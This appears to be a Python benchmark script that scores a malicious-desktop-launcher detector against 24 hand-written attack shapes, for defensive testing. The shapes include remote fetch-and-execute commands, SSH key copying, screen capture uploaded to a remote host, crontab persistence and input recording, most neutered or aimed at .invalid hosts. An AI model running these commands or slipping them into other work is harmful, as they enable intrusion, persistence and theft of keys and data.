"""Fifth blind round: 24 shapes written after version 0.3 (rules, positive
model and trained model) was frozen. Nothing was changed afterwards.
Shapes are only read, never run. Do not run them: a few name real system
commands. Network addresses use the reserved .invalid domain."""
import sys
from pathlib import Path

sys.path[:0] = [str(Path(__file__).parents[1]), str(Path(__file__).parents[1] / "tests"), str(Path(__file__).parent)]
from bench import BASELINES  # noqa: E402
from dwarpal import engine  # noqa: E402
from fixtures import FETCH, STOP, b64, launcher as L  # noqa: E402

SHAPES = {
    "base64 through python module": L(f'sh -c "echo {b64(FETCH)} | python3 -m base64 -d | sh"'),
    "wget writes then dot-sources": L(f'sh -c "{STOP}wget -qO /var/tmp/u http://stage.invalid/u; . /var/tmp/u"'),
    "curl config file": L("curl -K settings.conf"),
    "rsync from remote": L("rsync files.invalid::pub/run /home/u/.local/bin/run"),
    "ssh proxy command": L("ssh -o ProxyCommand=./run files.invalid"),
    "git clone with hooks": L("git clone http://files.invalid/r.git"),
    "docker with host disk": L("docker run -v /:/host files.invalid/img"),
    "perl one-liner socket": L("perl -MIO::Socket -e \"exit;IO::Socket::INET->new('files.invalid:80')\""),
    "python http one-liner": L("python3 -c \"exit();import http.client as h;exec(h.HTTPConnection('files.invalid').getresponse().read())\""),
    "bash -i with profile file": L("bash --rcfile notes.txt -i"),
    "xterm with long title trick": L("xterm -T Update -e sh notes.txt"),
    "flatpak-spawn host": L("flatpak-spawn --host sh notes.txt"),
    "appimage in Downloads": L("/home/u/Downloads/Viewer.AppImage"),
    "program with document name": L("./Order.pdf"),
    "opens html smuggling page": L("firefox file:///home/u/Downloads/order.html"),
    "electron app with inspect port": L("code --inspect-brk=9229"),
    "gdb runs shell": L("gdb -batch -ex 'shell ./run'"),
    "tmux starts a command": L("tmux new-session -d ./run"),
    "crontab from file": L("crontab notes.txt"),
    "loginctl linger": L("loginctl enable-linger"),
    "dbus asks systemd to start": L("busctl --user call org.freedesktop.systemd1 /org/freedesktop/systemd1 org.freedesktop.systemd1.Manager StartTransientUnit"),
    "keylogger-like input recording": L("xinput test-xi2 --root"),
    "screen capture to share": L("ffmpeg -f x11grab -i :0 http://files.invalid/up"),
    "copies ssh keys": L("sh -c \"exit 0; cp -r ~/.ssh /tmp/k\""),
}
MENU = {"firefox", "evince", "code", "xterm", "gimp", "soffice"}
if __name__ == "__main__":
    layers = {"rules only": dict(use_model=False), "rules + model": {}, "all layers": dict(outside=True), "all layers + menu list": dict(outside=True, menu=MENU)}
    for label, kw in layers.items():
        out = {n: engine.scan(d, "Notice.desktop", **kw).verdict for n, d in SHAPES.items()}
        print(f"{label:<24} flagged {sum(v != 'ALLOW' for v in out.values())} of {len(out)}  blocked {sum(v == 'BLOCK' for v in out.values())}  missed: {[n for n, v in out.items() if v == 'ALLOW'] if kw.get('outside') or not kw else '...'}")
    print({b: sum(f(d, "Notice.desktop") for d in SHAPES.values()) for b, f in BASELINES.items()})
